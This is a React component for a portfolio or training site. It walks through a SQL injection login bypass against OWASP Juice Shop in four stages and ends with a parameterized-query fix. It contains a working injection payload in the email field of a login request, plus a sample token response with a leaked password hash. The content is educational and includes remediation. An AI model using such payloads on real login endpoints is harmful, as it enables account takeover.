import { useState, useCallback } from 'react';
import { motion, AnimatePresence, useReducedMotion } from 'motion/react';
import {
  ChevronLeft,
  ChevronRight,
  Pause,
  Play,
  ShieldAlert,
  ShieldCheck,
  Database,
  Lock,
} from 'lucide-react';

const EASE_OUT = [0.23, 1, 0.32, 1];

const STAGES = [
  {
    id: 'stage-01',
    num: '01',
    label: 'Intercept',
    node: 'POST /rest/user/login',
    status: 'VULNERABLE_INPUT',
    title: 'Inject SQL comment syntax into the email JSON body',
    summary:
      "Burp Repeater sends an unparameterized email string ending in SQL single-quote and comment syntax ('--) alongside any arbitrary password.",
    codeLang: 'http',
    code: `POST /rest/user/login HTTP/1.1
Host: localhost:3000
Content-Type: application/json

{"email":"uvogin@juice-sh.op'--","password":"1234"}`,
  },
  {
    id: 'stage-02',
    num: '02',
    label: 'Inject',
    node: 'Sequelize Raw Query',
    status: 'AUTH_BYPASSED',
    title: 'Backend string concatenation comments out the password check',
    summary:
      'Because user input is interpolated directly into SQL, the database terminates the WHERE clause early and ignores the hashed password check entirely.',
    codeLang: 'sql',
    code: `-- Executed Backend Query:
SELECT * FROM Users
WHERE email = 'uvogin@juice-sh.op'--'
  AND password = '<ignored_hash>' AND deletedAt IS NULL;`,
  },
  {
    id: 'stage-03',
    num: '03',
    label: 'Extract',
    node: 'RS256 JWT Minted',
    status: 'P1_CRITICAL_ATO',
    title: 'Valid session token issued with leaked password hash',
    summary:
      'The server authenticates the attacker as the targeted user and returns a signed JWT whose payload exposes internal fields including the user password hash.',
    codeLang: 'json',
    code: `{
  "authentication": {
    "umail": "uvogin@juice-sh.op",
    "token": "eyJ0eXAiOiJKV1QiLCJhbGciOiJSUzI1NiJ9...",
    "leaked_hash": "05f92148b4b60f7dacd04cceebb8f1af"
  }
}`,
  },
  {
    id: 'stage-04',
    num: '04',
    label: 'Remediate',
    node: 'Parameterized Binding',
    status: 'PATCHED',
    title: 'Bind parameters safely & verify hashes in application logic',
    summary:
      'Replace string interpolation with Sequelize bound replacements or ORM findOne, compare Argon2id/bcrypt hashes outside SQL, and strip sensitive claims from JWTs.',
    codeLang: 'javascript',
    code: `const user = await UserModel.findOne({
  where: { email: req.body.email }
});
const valid = user && (await bcrypt.compare(req.body.password, user.password));`,
  },
];

const slideVariants = {
  enter: ({ direction, reduced }) => ({
    opacity: 0,
    x: reduced ? 0 : direction >= 0 ? 18 : -18,
  }),
  center: {
    opacity: 1,
    x: 0,
    transition: { duration: 0.24, ease: EASE_OUT },
  },
  exit: ({ direction, reduced }) => ({
    opacity: 0,
    x: reduced ? 0 : direction >= 0 ? -18 : 18,
    transition: { duration: 0.16, ease: EASE_OUT },
  }),
};

export default function KillChainMoment({ onReadFullReport }) {
  const [step, setStep] = useState(0);
  const [direction, setDirection] = useState(1);
  const [signalPaused, setSignalPaused] = useState(false);
  const shouldReduceMotion = useReducedMotion();

  const current = STAGES[step];
  const isPatched = step === STAGES.length - 1;

  const goToStep = useCallback(
    (nextIndex) => {
      if (nextIndex === step || nextIndex < 0 || nextIndex >= STAGES.length) {
        return;
      }
      setDirection(nextIndex > step ? 1 : -1);
      setStep(nextIndex);
    },
    [step]
  );

  return (
    <section id="killchain" className="scroll-mt-24 py-24">
      <div className="flex flex-col justify-between gap-6 sm:flex-row sm:items-end">
        <div>
          <p className="font-['Geist_Mono',ui-monospace,monospace] text-xs uppercase tracking-widest text-green-700 dark:text-green-400">
            {'02 // Anatomy of an Exploit'}
          </p>
          <h2 className="mt-2 text-3xl font-semibold tracking-[-0.03em] text-zinc-950 sm:text-4xl dark:text-zinc-50">
            OWASP Juice Shop SQLi Kill-Chain.
          </h2>
        </div>

        <div className="flex items-center gap-2">
          <button
            type="button"
            onClick={() => setSignalPaused((prev) => !prev)}
            aria-label={
              signalPaused ? 'Resume signal diagram' : 'Pause signal diagram'
            }
            className="pressable inline-flex items-center gap-1.5 rounded-full border border-zinc-300 bg-white px-3 py-1.5 font-['Geist_Mono',ui-monospace,monospace] text-[11px] text-zinc-600 hover:border-green-700/50 hover:text-zinc-900 dark:border-white/10 dark:bg-[#0A0E12] dark:text-zinc-400 dark:hover:border-green-500/40 dark:hover:text-zinc-200"
          >
            {signalPaused ? (
              <Play className="h-3 w-3" />
            ) : (
              <Pause className="h-3 w-3" />
            )}
            {signalPaused ? 'Resume Signal' : 'Pause Signal'}
          </button>

          <button
            type="button"
            onClick={onReadFullReport}
            className="pressable inline-flex items-center gap-1.5 rounded-full border border-green-700/30 bg-green-50 px-3.5 py-1.5 font-['Geist_Mono',ui-monospace,monospace] text-[11px] text-green-800 hover:bg-green-100 dark:border-green-500/30 dark:bg-green-500/10 dark:text-green-300 dark:hover:bg-green-500/20"
          >
            Open Full Writeup
          </button>
        </div>
      </div>

      <div className="mt-8 overflow-hidden rounded-2xl border border-zinc-200 bg-white/95 shadow-[0_8px_30px_rgba(0,0,0,0.04)] backdrop-blur-xs dark:border-white/10 dark:bg-[#0A0E12] dark:shadow-none">
        {/* Pulsing Architecture Signal Diagram */}
        <div className="border-b border-zinc-200 bg-zinc-50/90 px-5 py-5 dark:border-white/10 dark:bg-[#080B0E]">
          <div className="grid grid-cols-2 gap-3 sm:grid-cols-4">
            {STAGES.map((stage, idx) => {
              const active = idx === step;
              const passed = idx < step;
              return (
                <button
                  key={stage.id}
                  type="button"
                  onClick={() => goToStep(idx)}
                  aria-current={active ? 'step' : undefined}
                  className={`pressable relative flex flex-col items-start rounded-xl border p-3.5 text-left ${
                    active
                      ? 'border-green-600/60 bg-green-50 dark:border-green-500/50 dark:bg-green-500/10'
                      : passed
                        ? 'border-zinc-300 bg-white text-zinc-700 dark:border-white/15 dark:bg-white/[0.02] dark:text-zinc-300'
                        : 'border-zinc-200 bg-transparent text-zinc-500 hover:border-zinc-300 hover:text-zinc-800 dark:border-white/10 dark:text-zinc-500 dark:hover:border-white/20 dark:hover:text-zinc-300'
                  }`}
                >
                  <div className="flex w-full items-center justify-between font-['Geist_Mono',ui-monospace,monospace] text-[11px] tabular-nums">
                    <span
                      className={
                        active
                          ? 'text-green-700 dark:text-green-400'
                          : 'text-zinc-500'
                      }
                    >
                      {`${stage.num} // ${stage.label}`}
                    </span>
                    {idx === 3 ? (
                      <ShieldCheck
                        className={`h-3.5 w-3.5 ${
                          active
                            ? 'text-green-700 dark:text-green-400'
                            : 'text-zinc-400 dark:text-zinc-600'
                        }`}
                      />
                    ) : idx === 1 ? (
                      <Database
                        className={`h-3.5 w-3.5 ${
                          active
                            ? 'text-green-700 dark:text-green-400'
                            : 'text-zinc-400 dark:text-zinc-600'
                        }`}
                      />
                    ) : idx === 2 ? (
                      <ShieldAlert
                        className={`h-3.5 w-3.5 ${
                          active
                            ? 'text-amber-600 dark:text-amber-400'
                            : 'text-zinc-400 dark:text-zinc-600'
                        }`}
                      />
                    ) : (
                      <Lock
                        className={`h-3.5 w-3.5 ${
                          active
                            ? 'text-green-700 dark:text-green-400'
                            : 'text-zinc-400 dark:text-zinc-600'
                        }`}
                      />
                    )}
                  </div>
                  <span className="mt-1.5 font-['Geist_Mono',ui-monospace,monospace] text-xs font-medium text-zinc-900 dark:text-zinc-200">
                    {stage.node}
                  </span>
                </button>
              );
            })}
          </div>

          <svg
            aria-hidden="true"
            viewBox="0 0 800 18"
            className="mt-4 h-4 w-full"
            preserveAspectRatio="none"
          >
            <line
              x1="0"
              y1="9"
              x2="800"
              y2="9"
              className="stroke-zinc-300 dark:stroke-white/10"
              strokeWidth="2"
            />
            <line
              x1="0"
              y1="9"
              x2={`${((step + 1) / STAGES.length) * 800}`}
              y2="9"
              stroke={isPatched ? '#16a34a' : '#22c55e'}
              strokeWidth="2"
              className={`signal-line ${signalPaused ? 'signal-line-paused' : ''}`}
            />
          </svg>
        </div>

        {/* Direction-Aware Stage Content */}
        <div className="relative overflow-hidden p-6 sm:p-8">
          <AnimatePresence
            mode="popLayout"
            initial={false}
            custom={{ direction, reduced: shouldReduceMotion }}
          >
            <motion.div
              key={current.id}
              custom={{ direction, reduced: shouldReduceMotion }}
              variants={slideVariants}
              initial="enter"
              animate="center"
              exit="exit"
              className="grid grid-cols-1 items-start gap-6 lg:grid-cols-12"
            >
              <div className="lg:col-span-5">
                <span
                  className={`inline-block rounded-full border px-2.5 py-0.5 font-['Geist_Mono',ui-monospace,monospace] text-[10px] tracking-wider ${
                    isPatched
                      ? 'border-green-700/30 bg-green-50 text-green-800 dark:border-green-500/35 dark:bg-green-500/10 dark:text-green-300'
                      : 'border-amber-600/35 bg-amber-50 text-amber-800 dark:border-amber-500/35 dark:bg-amber-500/10 dark:text-amber-300'
                  }`}
                >
                  {current.status}
                </span>
                <h3 className="mt-3 text-xl font-semibold tracking-[-0.02em] text-zinc-950 dark:text-zinc-50">
                  {current.title}
                </h3>
                <p className="mt-3 text-sm leading-relaxed text-zinc-600 dark:text-zinc-400">
                  {current.summary}
                </p>
              </div>

              {/* Code console stays dark in both modes for syntax legibility */}
              <div className="overflow-hidden rounded-xl border border-zinc-900/15 bg-[#06080A] lg:col-span-7 dark:border-white/10">
                <div className="flex items-center justify-between border-b border-white/10 px-4 py-2 font-['Geist_Mono',ui-monospace,monospace] text-[11px] text-zinc-400">
                  <span>{current.node}</span>
                  <span>{current.codeLang}</span>
                </div>
                <pre className="overflow-x-auto p-4 font-['Geist_Mono',ui-monospace,monospace] text-xs leading-relaxed text-green-300">
                  <code>{current.code}</code>
                </pre>
              </div>
            </motion.div>
          </AnimatePresence>

          <div className="mt-7 flex items-center justify-between border-t border-zinc-200 pt-5 dark:border-white/10">
            <span className="font-['Geist_Mono',ui-monospace,monospace] text-xs text-zinc-500 tabular-nums">
              {`Stage ${step + 1} / ${STAGES.length}`}
            </span>

            <div className="flex items-center gap-2">
              <button
                type="button"
                onClick={() => goToStep(step - 1)}
                disabled={step === 0}
                aria-label="Previous exploit stage"
                className="pressable inline-flex items-center gap-1 rounded-full border border-zinc-300 px-3.5 py-1.5 text-xs font-medium text-zinc-700 hover:border-zinc-400 disabled:cursor-not-allowed disabled:opacity-35 dark:border-white/10 dark:text-zinc-300 dark:hover:border-white/25"
              >
                <ChevronLeft className="h-3.5 w-3.5" />
                Prev
              </button>
              <button
                type="button"
                onClick={() => goToStep(step + 1)}
                disabled={step === STAGES.length - 1}
                aria-label="Next exploit stage"
                className="pressable inline-flex items-center gap-1 rounded-full bg-green-700 px-3.5 py-1.5 text-xs font-semibold text-white hover:bg-green-800 disabled:cursor-not-allowed disabled:opacity-35 dark:bg-green-400 dark:text-black dark:hover:bg-green-300"
              >
                Next
                <ChevronRight className="h-3.5 w-3.5" />
              </button>
            </div>
          </div>
        </div>
      </div>
    </section>
  );
}